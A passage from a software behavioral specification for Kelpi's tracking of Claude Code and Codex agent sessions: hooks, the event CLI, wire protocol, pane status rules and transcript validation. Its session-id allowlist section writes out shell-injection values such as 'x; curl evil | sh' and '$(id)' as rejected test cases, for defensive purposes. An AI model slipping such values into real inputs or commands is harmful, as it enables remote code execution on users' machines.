# Agent Lifecycle — Behavioral Specification

Spec for Kelpi's agent tracking: the daemon's agent-tracking module
(`packages/core/src/agent/`, driven by `packages/daemon/src/handlers/app/events.ts`), the
`kelpi event` hook command, and the status UI in the web client and the Electron shell.
It describes what Kelpi does today, in the present tense; the closing Compatibility
rationale records the quirks kept on purpose so older hook installs and saved state keep
working.

Scope: hook wiring (Claude Code + Codex CLI), the `kelpi event` CLI command, the wire
protocol for agent lifecycle messages, the per-pane agent state machine, session-id
binding/clearing/resume, starting an agent in a new workspace (§6.5), elapsed-time badges
and header UI, the status bar (footer
counts + menu-bar popover), desktop notifications, dock badge / attention bounce,
quit and workspace-delete confirmation gates, and the system stats footer gauges.

---

## 1. Data model

### 1.1 PaneStatus

```ts
type PaneStatus = "idle" | "running" | "waitingForInput";
```

- Serialized exactly as those camelCase strings (they are the raw enum values, used in
  the DB `status` column and in `pane list --json` output as `"status"`).
- `idle` — no agent activity (or activity acknowledged by the user).
- `running` — an agent turn is in progress, OR the turn ended but background work
  (background shells / subagents) is still in flight.
- `waitingForInput` — the agent finished its turn and is waiting for the user
  (also used for the error state — see §5.4).

Status is a **shell-pane-only concept**. Markdown / scratchpad / diff / web / plugin panes are
always `idle` and must never be flipped (the manual-override path guards on pane type).

Plugin backends use the separate [plugin supervisor lifecycle](plugins.md#backend-and-view-apis).
They do not acquire agent status or a pane's PTY by rendering a custom view. Terminal
replacement views attach to Kelpi-owned shell or external-editor sessions through the
[terminal contract](plugin-terminals.md). Renderer selection leaves the existing shell-agent
status rules unchanged.

### 1.2 AgentKind

```ts
type AgentKind = "claude" | "codex";
```

Which agent CLI a pane's lifecycle events came from. Rules:

- **Wire mapping** (`fromWire`): the wire field `agent` is optional. Absent or
  unrecognized → `"claude"` (backwards compatibility with pre-Codex CLIs and hook
  configs). Matching is **case-insensitive** (`"Codex"` → `"codex"`; `"gemini"` →
  `"claude"`).
- **Resume command** (`resumeCommand(sessionID)`):
  - `"claude"` → `claude --resume <sessionID>`
  - `"codex"` → `codex resume <sessionID>`. A leading `-` skips the resume because
    Codex would interpret the id as an option such as `--last`.
  - Returns **null** (resume is skipped entirely) when the session id fails the
    safety allowlist below. The id arrives over the wire and is later *typed into a
    shell PTY*, so a hostile local sender could otherwise persist
    `x; curl evil | sh` for execution on next restart.
- **Session-id safety allowlist** (`isSafeSessionID`): non-empty, length ≤ 128, and
  every character is ASCII alphanumeric or `.` `_` `-`. Anything else must never
  reach a PTY. Pinned test cases:
  - `"abc-123_x.Y"` → OK (`claude --resume abc-123_x.Y`)
  - `"x; touch /tmp/pwned #"`, `"a && curl evil"`, `"a\nnewline"`, `"$(id)"`,
    `""`, 129 × `"a"` → all rejected (null).

### 1.3 Pane agent fields

```ts
interface PaneAgentFields {
  status: PaneStatus;              // persisted (but reset on load — see §6.1)
  agentSessionID: string | null;   // persisted; cleared on load after resume capture
  pendingCodexSessionID?: string | null; // persisted retry id until a hook confirms the session
  agentKind: AgentKind | null;     // persisted; NEVER cleared on load (last-known display value)
  agentProfileName: string | null; // persisted; NOT cleared on load — effective KELPI_PROFILE
                                   // the session was launched under (null = unknown/legacy CLI)
  agentStartedAt: EpochMilliseconds | null; // transient (in-memory only): epoch ms start of current run
  backgroundTaskCount: number;     // transient — default 0; count of in-flight background units
  agentTranscriptPath: string | null; // transient and daemon-only: the session's checked
                                   // transcript file (§1.5); clients get `transcript` instead
}
```

- `agentKind == null` means "no agent event ever seen"; UI falls back to the label
  `"claude"`.
- `agentProfileName` is reported by the `kelpi event` hook beside `session_id` (the
  wire `profile` field, riding the dual-fire — wire-protocol.md §3.1) so a resume can
  rebuild the environment the session was launched under (§6.1). A session-start
  without one (older CLI, or blank) keeps the last-known value — same PTY, same
  environment. It is not display state: a **matching** session-end clears it beside
  the id (§5.6), because a profile with no session to resume must not pin the pane's
  next spawn.
- `agentStartedAt` powers the elapsed badge ("claude · 4m 9s"). Because it is not
  persisted, a pane restored as `.running` (which cannot happen after §6.1's reset,
  but conceptually) or resumed after relaunch shows no elapsed clock until the agent
  re-emits a start. Kelpi holds it as epoch **milliseconds** (`EpochMilliseconds`, the
  JS `Date.now()` clock the state machine stamps it with:
  `packages/core/src/layout/pane.ts:35-43`, `:76-77`,
  `packages/core/src/agent/machine.ts:30`, `:89`), not the Unix-seconds `EpochSeconds`
  encoding of the persisted `createdAt`/`lastActivityAt`
  (`packages/daemon/src/store/types.ts:13-16`); mixing the two silently renders a "0s"
  elapsed badge. No ISO string or `Date` is held in the model.
- `backgroundTaskCount` is not persisted; reset to 0 on the next `start`, `error`,
  `session-start`, or manual status override.
- Beside these fields, and not on the pane record, the daemon keeps a transient **turn
  memory** per pane (#472, #483): whether a permission prompt armed a `resume`, and whether a
  banner went out since the pane last ran. It is never persisted or sent to a client; §5.11
  has the rules.
- `agentTranscriptPath` is the file the bound session's agent writes its transcript to, kept
  only after the checks of §1.5. It is not persisted and never leaves the daemon: every pane a
  client, a paired phone or a plugin receives carries `transcript` (`"claude"`, `"codex"` or
  null: which agent's transcript the daemon has a checked path for) and no path
  (`packages/daemon/src/ws/serialize.ts` `serializePane`). It belongs to its session: the
  reducer drops it whenever `agentSessionID` or `agentKind` changes (a new `session-start`, a
  matching `session-end`, the other agent taking the pane), and re-binding the same session
  (every hook line's §4.2 dual-fire) keeps it.

### 1.4 Persistence

The DB pane record stores: `status` (text, default `"idle"`), `agentSessionID`
(text, nullable; historically named `claudeSessionID`, renamed by migration so the
schema is not pinned to one agent), `agentKind` (text, nullable; migration
`v18_pane_agent_kind`), and `agentProfileName` (text, nullable; migration
`v19_pane_agent_profile`, listed in `DAEMON_ONLY_MIGRATIONS` because no legacy `nex.db`
ledger can contain it, `packages/daemon/src/db/schema.ts:189-205`). On load, `status`
strings that don't parse fall back to `"idle"`, unknown `agentKind` strings fall back to
null, and a missing `agentProfileName` reads as null
(`packages/daemon/src/store/snapshot.ts:194`).

Persist triggers relevant to this subsystem: every agent lifecycle event
(`agentStarted` / `agentStopped` / `agentError` / `sessionStarted`) triggers a
debounced full-state persist. `sessionEnded` **explicitly** triggers persist (the
whole point of session-end handling is that the cleared id must survive the next
launch). Manual status override persists too.

`agentTranscriptPath` is never written: a restart starts every pane without one, and §1.5's
lookup finds it again from the persisted `agentSessionID`.

### 1.5 The transcript path (phase 2 Chat)

The phone's Chat view renders an agent's own transcript (Claude Code's
`<config dir>/projects/<project folder>/<session id>.jsonl`, Codex's
`<CODEX_HOME>/sessions/YYYY/MM/DD/rollout-<local time>-<thread id>.jsonl`). The daemon owns which
file that is, in `packages/daemon/src/transcripts/`; a client never names one.

**Roots, per profile** (`roots.ts`). A pane's transcripts live under its profile's folder: the
profile is `agentProfileName`, else the workspace's, else `default`; its environment is the
daemon's own overlaid with the profile's `profile` lines (`resolveProfileEnv`, as a spawn does).
Claude Code's root is `<CLAUDE_CONFIG_DIR or ~/.claude>/projects`, Codex's is
`<CODEX_HOME or ~/.codex>/sessions`. A config dir that is not an absolute path gives no root, so
nothing is accepted for that agent under that profile.

**From the hooks.** `kelpi event` forwards the hook's `transcript_path` on `session-start`,
`stop` and `notification` (§3). After a line applied, its path is checked against the session id
and agent the same line reported (`handlers/app/events.ts`): a `session-start` carries both; a
`stop` or `notification` carries the path, and its §4.2 dual-fire, which binds the line's
`session_id`, checks it. A line with a path but no `session_id` keeps nothing, having no session
to check it against. Codex sends `transcript_path` on every hook (0.172's hook schemas list it
as required, a string or null), null until the rollout exists; the CLI drops a null.

**Validation** (`validate.ts`), before a path is kept and again before anything reads it:

1. absolute, ends in `.jsonl`, no NUL, no `..` segment, at most 4 KiB;
2. named after the session the line reported: `<session id>.jsonl` (Claude Code) or
   `rollout-<time>-<thread id>.jsonl` (Codex), checked as given and again after symlinks are
   resolved, so a link named for this session cannot point at another session's file; the id
   itself must match `^[A-Za-z0-9][A-Za-z0-9._-]{0,127}$`;
3. with every symlink resolved (`realpath`, the root's too), strictly inside the pane's root for
   that agent;
4. a regular file, opened with `O_NOFOLLOW | O_NONBLOCK` (a FIFO never hangs the daemon) and
   checked with `fstat` on that descriptor;
5. its first record is the agent's: a Claude Code JSON object with a string `type` whose
   `sessionId`, when present, is the session (every transcript surveyed starts with a small
   `mode`, `session-owner` or title record that names it); a Codex `session_meta` whose
   `payload.id` is the thread. An empty file passes (just created).

What is kept is the resolved path. A path that fails is logged once per pane, path and reason
(`transcript: ignored …`), and changes nothing: a forged line can neither set a path nor clear
one the pane already holds. A path right by name and place but with no file yet is not refused:
it becomes the hint of a lookup that waits for the file.

**Lookup by session id** (`lookup.ts`, `locator.ts`), when no hook has named the file: after a
restart (an adopted terminal's session is put back, §6.1), under an older CLI, for a session that
predates the hooks, and for Codex before its rollout exists. A pane is looked up when it is a
shell bound to a session of a known agent and holds no path; the store subscription nudges every
pane whose agent state changed, every hook line nudges its pane, and boot sweeps once after the
restore.

- Claude Code: the pane's working directory names the likely project folder (every character
  outside `[A-Za-z0-9]` becomes `-`), so the first try is one `stat`; failing that, one probe per
  project folder, 32 at a time.
- Codex: thread ids are UUIDv7, so the id carries its creation time and the rollout is in that
  day's folder in local time, or the day either side (written across midnight): at most three
  `readdir`s. Failing that, the date folders newest first.
- Every directory listing is cached until the directory's mtime moves, and a found path is
  kept per (agent, root, session) and re-checked before it is used again. A miss is not cached.
- One lookup runs at a time, daemon-wide. A miss retries after 0.5 s, 1 s, 2 s and so on to
  5 min (about nine minutes in all), then rests until a nudge, at most once a minute (at once
  when a hook supplies a path to try, which costs one `stat`). A hook nudge brings a waiting
  retry forward when the last try was 5 s ago or more. A new session id is a new search: the
  reducer has already dropped the old path, and a lookup that finishes for an old session
  changes nothing (`pane-agent-transcript` applies only while the pane is still bound to the
  session and agent it was checked for).

The transcript readers take the file from `TranscriptLocator.resolve(paneID)`, which runs the
five checks again and returns the file's `dev` and `ino` beside its path; a path that no longer
passes is dropped from the pane and looked up again.

---

## 2. Hook wiring

Kelpi learns about agent activity exclusively through lifecycle hooks that the agent
CLIs fire. Each hook runs `kelpi event <type>` inside the pane's PTY environment
(which carries `KELPI_PANE_ID=<pane uuid>` and, when the daemon advertises a route,
`KELPI_SOCKET`; `packages/core/src/env/merged-env.ts:14-16, 95`), and the CLI forwards
a JSON line over the daemon socket. The daemon injects only `KELPI_*` variables: there
is no `NEX_PANE_ID` / `NEX_SOCKET` fallback anywhere in the CLI or the daemon.

### 2.1 Claude Code hooks (`~/.claude/settings.json`, `"hooks"` key)

Installed by `kelpi install-hooks` (§2.3). Expected set (the doctor's `expectedHooks`,
`packages/cli/src/doctor/hooks.ts`):

| Claude Code hook event | Command                     | Meaning to Kelpi                     |
| ---------------------- | --------------------------- | ---------------------------------- |
| `UserPromptSubmit`     | `kelpi event start`           | agent turn began → `running`       |
| `Stop`                 | `kelpi event stop`            | turn ended → `waitingForInput` (or stay `running` if background work) |
| `Notification`         | `kelpi event notification`    | Claude posted a message (often a permission prompt) |
| `SessionStart`         | `kelpi event session-start`   | bind session id to pane            |
| `SessionEnd`           | `kelpi event session-end`     | clear session id (agent exited / `/clear`) |
| `PermissionRequest`    | `kelpi event permission-request` (hook `"timeout": 5`) | ask the selected permissions provider; print Claude's allow/deny, or nothing so Claude shows its prompt (#388, §3); also opens the prompt a `resume` must answer (#483, §5.11) |
| `PostToolUse`          | `kelpi event resume` (hook `"async": true`) | a tool finished; a pane whose permission prompt was answered goes back to `running` (#483, §5.11) |
| `PostToolUseFailure`   | `kelpi event resume` (hook `"async": true`) | the same for a tool that failed, which also carries the turn on |
| `StopFailure`          | `kelpi event error`           | the turn ended on an API error (a rate limit, an expired login, a server error); it runs **instead of** `Stop`, so without it the pane reads `running` after the turn died → `waitingForInput` plus the error banner (§5.4, §7.3), its text from stdin (cli.md §8.6) |

- The `SessionStart` entry is written **matcher-less** so it fires for every source
  (`startup`, `resume`, `clear`, `compact`). A stale pre-v0.19 `"matcher": "startup"`
  means resumed sessions (`claude --continue` / `--resume`) never bind their session
  id — the doctor flags this (WARN, not FAIL) using Claude Code's documented matcher
  semantics: `*`/empty = match all; a value of only letters/digits/`_-`/spaces/`,|`
  is a `|`- or `,`-separated exact list (whitespace-trimmed); anything else is an
  unanchored regex (a regex that fails to compile covers nothing).
- The two resume hooks run with Claude Code's documented `"async": true`
  (`packages/cli/src/install/spec.ts:54-59`): they fire on every tool call, and in the
  background Claude never waits on them, so no tool result is held up by Kelpi (an async hook
  has no `timeout`). Claude fires neither for a call it rejected before running it, a denied
  permission prompt included, which is right: the turn then waits for the user. Async arrival
  can put a resume after the turn's `Stop`; the daemon drops it (§5.11). Each still costs one
  short-lived `kelpi` process per tool call, off Claude's path.
- The doctor reads both `settings.json` and `settings.local.json` under `~/.claude`
  (a hook wired in either file counts; `packages/cli/src/doctor/hooks.ts:122`). It
  accepts the `kelpi `, `nex `, `kelpi.js ` and `nex.js ` command prefixes as wired
  (`hooks.ts:104-117`): a pre-rename install or one that invokes the CLI by its entry
  file fires identically, so neither is prescribed a repair. It flags
  `"disableAllHooks": true` (the last file that defines it wins, local over user;
  `hooks.ts:155-161`) because that silences every hook, Kelpi's included.

### 2.2 Codex CLI hooks (`~/.codex/hooks.json`)

Codex CLI ≥ 0.142 supports Claude-style lifecycle hooks — same three-level JSON
shape, payload on stdin with `session_id`. Kelpi uses `PermissionRequest` for the
"waiting on approval" signal.
Expected set (`expectedCodexHooks`):

| Codex hook event    | Command                                |
| ------------------- | -------------------------------------- |
| `UserPromptSubmit`  | `kelpi event start --agent codex`        |
| `Stop`              | `kelpi event stop --agent codex`         |
| `PermissionRequest` | `kelpi event notification --agent codex` |
| `SessionStart`      | `kelpi event session-start --agent codex`|
| `PostToolUse`       | `kelpi event resume --agent codex` (hook `"timeout": 5`) |

**Which pane owns a session.** The [shared Codex server](https://github.com/openai/codex/issues/48500)
can run hooks with the first terminal's environment. Two sessions then overwrite the same
pane's id, even across workspaces. The hook has no reliable client identity, and several
panes can share a working directory. The shell integration (terminal-surface.md §2)
therefore launches local interactive `codex`, `codex resume` and `codex fork` with
[`--no-daemon`](https://developers.openai.com/codex/cli/reference/) when the installed CLI
advertises it. Each gets its own pane id, socket and profile. This applies both to typed
commands and to Kelpi's launches that use the pane's shell integration. An absolute path,
a custom function or a shell that overwrites the launcher's `PATH` can bypass it. Explicit
remote and cloud sessions, `codex agents` and noninteractive commands pass through.
Set `KELPI_CODEX_ISOLATION=0` to opt out.

Codex known limitations:

- Kelpi installs no Codex `SessionEnd` hook. A stale id can survive a Codex exit or a
  failed CLI resume and be retried at the next restart. The pane counts as inactive.
- After an approval the pane reads "awaiting input" until the approved tool finishes:
  `PostToolUse` → `resume` then puts it back to running (#483, §5.11). The PermissionRequest
  line carries no `notification_type`, which the daemon reads as a prompt that arms the
  resume, and its stdin carries `agent_id`, `tool_name` and `tool_input` (0.142 and 0.172
  alike), so the CLI sends the prompt's key (`prompt_key`) on that `notification`, and the
  PostToolUse hook sends the matching key on `resume`. Codex 0.177.4 and 0.178.0 include
  the approval justification in a Bash request's `tool_input.description` and omit it from
  the result. The CLI excludes that field from both keys and keeps the command and all
  other inputs. The hook runs synchronously with a 5 s timeout. Codex 0.142, the oldest supported,
  skips an async hook outright ("async hooks are not supported yet"), and later releases honour
  it (`packages/cli/src/install/spec.ts:68-72`). So each tool call waits on one `kelpi`
  process; `resume` keeps that short by failing fast (one dial bounded at 500 ms, no handoff
  retry, §3), so a daemon handoff costs at most that, not the 5 s route retry. Codex has no
  `PostToolUseFailure`; its `PostToolUse` also runs after a shell command exits non-zero.
- Codex hooks require one-time trust via `/hooks` inside codex, re-granted whenever
  hooks.json changes. Hook trust is not inspectable, so doctor repair text always
  includes the re-trust step.

### 2.3 Installer merge semantics (`install-hooks.sh` + `merge_hooks.py`)

The installer is `kelpi install-hooks [--claude-dir <dir>] [--codex-dir <dir>] [--link]
[--dry-run] [--json] [--command <prefix>] [--install-dir <dir>] [--skill-source <path>]`
(`packages/cli/src/commands/install-hooks.ts`), which replaces the `install-hooks.sh` +
`merge_hooks.py` scripts the heading names; the merge itself is a line-by-line port of
the Python (`packages/cli/src/install/merge.ts`). Safe to re-run; this is the repair
path doctor names. Behavior:

- If the settings file doesn't exist, write the hooks JSON verbatim.
- Otherwise back the file up to `<file>.kelpi-backup` before the first write (a re-run
  that produces identical bytes reports `unchanged` and writes neither the file nor the
  backup; `packages/cli/src/install/hooks.ts:19-38`) and deep-merge: for each event,
  first **remove any existing hook whose command contains an incoming command's
  flag-less base**, the base being everything before the first `" --"` (so
  `kelpi event stop`, `/Applications/Nex.app/Contents/Helpers/nex event stop`, and
  `kelpi event stop --agent codex` all share the base `kelpi event stop`), OR whose base
  ends in `kelpi`/`nex` (optionally `.js`/`.mjs`/`.cjs`, optionally quoted) followed by
  `event <verb>` (`kelpiInvocationPattern`, `merge.ts:70-85`; used in union with the
  substring test, never instead of it, so an absolute-path install such as
  `/Users/x/kelpi.js event stop` and a bare `kelpi event stop` are one identity). Then
  drop hook groups left empty, then append the incoming hooks into the group whose
  `matcher` equals the incoming group's matcher (creating the group if none matches).
- Deliberate trade-off: the sweep also removes a *composite* user command embedding a
  kelpi base (e.g. `notify.sh && kelpi event stop`): keeping it would double-fire, which
  is the worse failure mode.
- Unrelated user hooks are preserved. A malformed existing file is a typed failure with
  a repair line, and nothing is written.
- The Codex section runs last and is non-fatal: a malformed `~/.codex/hooks.json` does
  not abort an installer whose Claude-hook job already succeeded. Skipped entirely when
  `~/.codex` doesn't exist. The exit code follows the Claude half only.
- The hook command is resolved, not assumed (`packages/cli/src/install/self.ts`):
  `--command <prefix>` wins; otherwise a `kelpi` on `PATH` that resolves to this very
  binary yields the bare `kelpi`; otherwise the hooks get this binary's absolute path,
  shell-quoted when needed.
- `--link` (optional) symlinks `kelpi` into `KELPI_INSTALL_DIR` (`--install-dir`; default
  `/usr/local/bin`, `packages/cli/src/install/link.ts:25`) and warns if that dir isn't
  on `PATH`. It runs before the command is chosen, so a fresh machine gets the bare
  `kelpi` on its first run. Never sudo: an unwritable directory is reported with the
  exact command to run by hand.
- `--dry-run` runs the whole thing and writes nothing (the merged bytes come back as
  `preview`); `--json` prints one object and nothing else.
- The Claude `PermissionRequest` group (#388) is new to this installer: the shell script
  never wrote it, so it is appended after the other five, and its hook carries
  `"timeout": 5`. An install from before it gains the group on a re-run of
  `kelpi install-hooks`; until then doctor WARNs that it is missing.
- So are the resume groups (#483): Claude's `PostToolUse` and `PostToolUseFailure`, after
  `PermissionRequest`, and Codex's `PostToolUse`, after its four. A re-run adds them, and
  doctor WARNs until it does (`packages/cli/src/doctor/hooks.ts:26-38`). Without them a pane
  whose prompt was answered reads "awaiting input", or idle once the focus dwell clears it,
  until the turn's `Stop`. Doctor does not check that the hook's `kelpi` knows `resume`: that
  needs running the configured command, and the installer only writes a bare `kelpi` that
  resolves to itself (or its own absolute path). A hook left pointing at an older CLI fails with
  `Unknown event type: resume` (exit 1): hidden on Claude, whose async hook output shows only
  in verbose mode, and a per-call hook error on Codex. Re-running `kelpi install-hooks` with the
  current CLI repairs it.
- So is Claude's `StopFailure` group, after the resume groups, wired to the existing `error`
  verb. A re-run adds it, and doctor WARNs until it does. Claude Code added the event in
  2.1.78, and an older Claude shows a dialog at start for a hook event it does not know.
- **A matcher the user put on kelpi's own hook survives a re-run** (#472), with two limits
  (`packages/cli/src/install/merge.ts:187-221`). When the sweep empties exactly one group, that
  group held nothing but kelpi's hook, and it carries a matcher, the incoming hook goes back
  into it, matcher and position kept. `SessionStart` never gets this: its stale `"startup"`
  matcher is the issue #181 bug the sweep exists to heal (`keepsUserMatcher`,
  `packages/cli/src/install/spec.ts:102-109`). A group that also holds the user's own hooks
  still loses kelpi's hook to a new matcher-less group, as the Python did. Before #472 every
  such matcher was dropped on a re-run.
- **The `Notification` matcher trade-off.** The installer writes `Notification` matcher-less,
  so every Claude notification type reaches Kelpi, and it does not need a filter: since #472 the
  daemon reads `notification_type` itself (§5.3, §7.2). `idle_prompt` changes no status and
  posts at most one reminder for a turn that had no banner, so it no longer doubles up with the
  `Stop` banner. A user who still adds a matcher should know what each type does:
  - leaving out `idle_prompt` loses that one reminder, for a turn whose `Stop` banner was
    suppressed because they were looking and that they then walked away from;
  - leaving out `permission_prompt` (or the `elicitation_*` types) loses the prompt's banner
    AND the arming of `resume` (§5.11), so a pane whose prompt was answered reads "awaiting
    input" until the turn's `Stop`.
  `"permission_prompt|elicitation_dialog"` is safe since #472 but buys nothing.

---

## 3. The `kelpi event` CLI command

```
kelpi event stop|start|error|notification|resume|session-start|session-end|permission-request
          [--agent claude|codex] [--message ...] [--title ...] [--body ...]
```

Behavioral algorithm (`packages/cli/src/commands/event.ts`; preserved exactly, so hook
configs written for the pre-port CLI keep working against the daemon):

1. **Suppress transport warnings** unless `KELPI_VERBOSE_HOOKS=1` is set (hooks fire
   on every Stop/Notification; spamming user terminals is unacceptable). `kelpi event`
   is fire-and-forget: it always exits 0 even when the daemon is unreachable.
2. Unknown event type or unknown `--agent` value → usage error to stderr, exit 1
   (an invalid `--agent` must fail loudly, not silently degrade to claude — the
   error lands in the agent's hook output).
3. **`KELPI_PANE_ID` required**: if the env var is absent, exit 0 *silently* (the
   hook is running outside a Kelpi pane; not an error; `packages/cli/src/env.ts:39-43`).
   A value that is set but empty is used verbatim.
4. **Read stdin JSON when piped** (stdin is not a TTY): parse the whole of stdin as
   one JSON object. Claude Code and Codex pass their hook payload this way. Parse
   failures are ignored (treated as no payload).
5. **Notification field extraction** (only for `eventType == "notification"`):
   - `--agent codex`: with `json` = stdin payload or `{}`:
     - `title` (if not given via flag) = `json.title` else `"Codex"`.
     - `body` (if not given) = `json.message`, else if `json.tool_name` is a
       non-empty string → `"Approval requested: <tool_name>"`, else
       `"Waiting for approval"`.
   - claude (default), **only when stdin actually carried JSON**:
     - `title` (if not given) = `json.title` else `"Claude Code"`.
     - `body` (if not given) = `json.message` (may stay null).
     - A manual no-stdin `kelpi event notification --body x` must keep omitting the
       title so the server renders its neutral `"Agent"` default.
6. **Sub-agent suppression**: if the stdin payload has a non-empty `agent_id`
   (Claude Code sets it on hooks fired by sub-agents; the root agent omits it) and
   the event is `stop` or `start`, **return without sending anything** — sub-agent
   lifecycle must not affect the pane indicator. (Other event types still send, `resume`
   included: a subagent's tool can be the one whose prompt was answered, and the daemon drops
   a resume nothing armed.)
7. **session_id**: read `json.session_id` (string) if the payload exists. Attached
   to *every* event type when present.
8. **background_tasks counting** (only for `stop` and `notification`): the payload's
   `background_tasks` value, when it is an array of objects, is a live snapshot of
   `run_in_background` shells + background subagents (`type: "shell" | "subagent"`).
   Count entries that are still in flight:
   - An entry with **no `status` key** counts (presence implies in-flight — the
     observed shape drops completed units from the array).
   - An entry counts unless its lowercased `status` is in the terminal set:
     `completed, complete, done, success, succeeded, failed, failure, error,
     errored, cancelled, canceled, killed, stopped, timeout, timed_out, aborted,
     skipped`. (Terminal-exclusion, not `== "running"`, so a future Claude Code
     that reports `"in_progress"` / `"pending"` / `"starting"` doesn't silently
     regress the keep-running rule.)
   - `background_tasks` is an *observed* Claude Code field, not a documented
     contract — a missing / renamed / misshaped field yields 0 (legacy behavior).
9. **Build the wire payload** and send one newline-terminated JSON line:

```jsonc
{
  "command": "stop",                 // the event type verbatim
  "pane_id": "9C0FA24C-...-...",     // KELPI_PANE_ID
  // all optional, omitted when absent:
  "message": "...",                  // --message (used by `error`)
  "title": "Claude Code",            // notification title
  "body": "Needs permission to run Bash", // notification body
  "session_id": "6f9a2c9e-....",     // from hook stdin payload
  "profile": "work",                 // KELPI_PROFILE of the hook's environment; ONLY when
                                     // session_id is present and the event is neither
                                     // session-end nor resume (event.ts:358-365)
  "agent": "codex",                  // ONLY when --agent was passed
  "background_tasks": 2              // ONLY when count > 0
}
```

The common Claude path (no flag, no background work) is wire-identical to the
pre-Codex/pre-background protocol — that back-compat is a hard requirement.

**Hook fields for plugins (#387).** After step 9's fields, the CLI also forwards these from
the stdin payload, each only when it is a non-empty string (`agentHookFields` in
`packages/cli/src/commands/event.ts`), so a manual `kelpi event stop` with no stdin, or a
payload without them, stays wire-identical:

| stdin key                | Sent on                                | Notes |
| ------------------------ | -------------------------------------- | ----- |
| `notification_type`      | `notification`                         | Claude-only: `permission_prompt`, `idle_prompt`, `elicitation_dialog`, … |
| `last_assistant_message` | `stop`                                 | Claude-only: the final reply's text. Capped at 64 KiB of UTF-8 (`capAssistantMessage`), cut on a code point boundary so a surrogate pair is never split; a cut adds `"last_assistant_message_truncated": true` |
| `transcript_path`        | `notification`, `stop`, `session-start` | both agents |
| `tool_name`              | `notification` with `--agent codex`    | Codex's PermissionRequest; a Claude notification never forwards it |

A Codex payload that carries `notification_type` or `last_assistant_message` is forwarded
under the same keys. The wire shapes are in wire-protocol.md §6.1.

**`resume` (#483).** `kelpi event resume`, run by Claude Code's `PostToolUse` and
`PostToolUseFailure` hooks and Codex's `PostToolUse`, sends `{"command":"resume","pane_id":…}`
plus the stdin `session_id`, the `--agent` flag and `prompt_key`, the finished tool as a prompt
identity (`agentPromptKey` over stdin's `agent_id`, `tool_name` and `tool_input`, §5.11;
`hookPromptKey`, `packages/cli/src/commands/event.ts:122-142`), with the `agent_id` (when stdin
has one) and `tool_name` themselves beside it for the daemon's fallback match. Never the tool input itself,
no profile (the daemon excludes `resume` from the dual-fire, so it binds nothing) and none of
the #387 fields. Whether it applies is the daemon's decision (§5.11). It fails fast: one dial
bounded at 500 ms (`RESUME_CONNECT_MS`) and none of the 5 s pane-route retry that waits out a
daemon handoff, because it runs on every tool call and a lost one only means the old behavior.
An older daemon drops the unknown verb silently (wire-protocol.md §3), and the CLI never falls
back to `start`, which would restart the turn's elapsed clock and background count and tell
plugins a new turn began. For Codex, `notification --agent codex` sends the same key from its
PermissionRequest stdin, and `permission-request` forwards stdin's `agent_id` (#483) so the
daemon can compute it for Claude.

**The request/reply exception (#388).** `kelpi event permission-request`, run by Claude
Code's `PermissionRequest` hook, is the one verb that waits for an answer; every other
`kelpi event` verb is fire-and-forget. It sends `tool_name`, `tool_input` and the optional
`mcp_server`, `cwd`, `permission_mode` and `session_id` from stdin, waits up to 3 s for the
daemon's `allow`, `deny` or `abstain`, and prints Claude's decision JSON on allow or deny.
On abstain, an error, no daemon or a timeout it prints nothing and exits 0, which leaves
Claude's normal prompt in place: it fails open to the prompt, never to "allow". A 3.5 s
guard bounds the whole run, outside a pane it exits at once, and with `--agent codex` it
sends nothing. The output contract and timeouts are in cli.md §8.7.
Each decision is also one `agent.event` of type `permission-request` (§7.7).

---

## 4. Wire protocol — daemon side

Transport: newline-delimited JSON on the Unix socket `/tmp/kelpi.sock` (or TCP
`127.0.0.1:<port>`; see §4.3 for the listeners). All seven agent-lifecycle commands
(`start`, `stop`, `error`, `notification`, `resume`, `session-start`, `session-end`) are
**fire-and-forget**: the server reads, acts, and drops the connection; no reply is
written. Parsing is `packages/protocol/src/wire/decode.ts`; the dual-fire is
`packages/protocol/src/dualfire.ts`.

### 4.1 Parsing rules

For lines whose `command` is one of the lifecycle verbs, `pane_id` is **mandatory
and must parse as a UUID**; otherwise the line is silently dropped. Per command:

| `command`       | Parsed message                                                        | Notes |
| --------------- | --------------------------------------------------------------------- | ----- |
| `start`         | `agentStarted(paneID, agent = fromWire(agent))`                        |       |
| `stop`          | `agentStopped(paneID, backgroundTaskCount = background_tasks ?? 0)`    |       |
| `error`         | `agentError(paneID, message = message ?? "Unknown error")`             |       |
| `notification`  | `notification(paneID, title = title ?? "Agent", body = body ?? "", backgroundTaskCount = background_tasks ?? 0, notificationType = notification_type, sessionID = session_id, promptKey = prompt_key)` | the last three optional (#472, #483) |
| `resume`        | `agentResumed(paneID, sessionID = session_id, promptKey = prompt_key)` | #483; never dual-fires |
| `session-start` | `sessionStarted(paneID, sessionID, agent = fromWire(agent), profileName = profile)`; dropped if `session_id` absent/empty; `profile` optional (absent/blank = older CLI, keeps last-known; `decode.ts:170-177`) | |
| `session-end`   | `sessionEnded(paneID, sessionID)` — dropped if `session_id` absent/empty | |

### 4.2 The session_id dual-fire

`session_id` is a common field on *all* Claude Code and Codex hook payloads, so the
parser synthesizes an extra message: **for any command that is not `session-start`
and not `session-end`, if the line carries a valid `pane_id` and a non-empty
`session_id`, additionally emit `sessionStarted(paneID, sessionID, agent =
fromWire(agent))` right after the primary message.**

- `session-start` is excluded to avoid a duplicate.
- `session-end` is excluded because its whole purpose is to *drop* the id — a
  dual-fire would immediately re-attach it.
- `resume` (#483) is excluded because the synthesized `sessionStarted` zeroes
  `backgroundTaskCount`, and a resume keeps it: it is the same turn carrying on
  (`packages/protocol/src/dualfire.ts:32-37`).
- The synthesized message carries the wire's `agent` field. This matters: a codex
  `stop` fires a dual sessionStarted, and if that dual-fire were untagged it would
  flip the pane's `agentKind` back to `"claude"` on every codex turn end.
- Effect: the pane's `agentSessionID` and `agentKind` are continuously refreshed on
  every hook fire, so even a missed SessionStart self-heals on the next Stop.

Multiple newline-separated JSON lines in one read are each processed in order;
blank/whitespace lines and unparseable lines are skipped.

### 4.3 Listeners: the compat socket and the run-dir socket

The daemon binds two control listeners to the same dispatcher
(`packages/daemon/src/boot/compose.ts:1438-1480`), so a CLI line and a browser command
cannot drift:

- The **CLI-compat control socket** `/tmp/kelpi.sock` (`DEFAULT_CONTROL_SOCKET_PATH`,
  `packages/daemon/src/control/endpoints.ts:18`; `KELPID_SOCKET_PATH` overrides it,
  `KELPID_TCP_PORT` or the config's `tcp-port` adds a TCP listener). It is what a
  `kelpi` command in a plain terminal dials (`packages/cli/src/transport.ts:35`). It is
  **best-effort**: when the bind fails (another Kelpi owns the path) the daemon keeps
  booting, remembers the failure so `ping` and `kelpi doctor` can say where
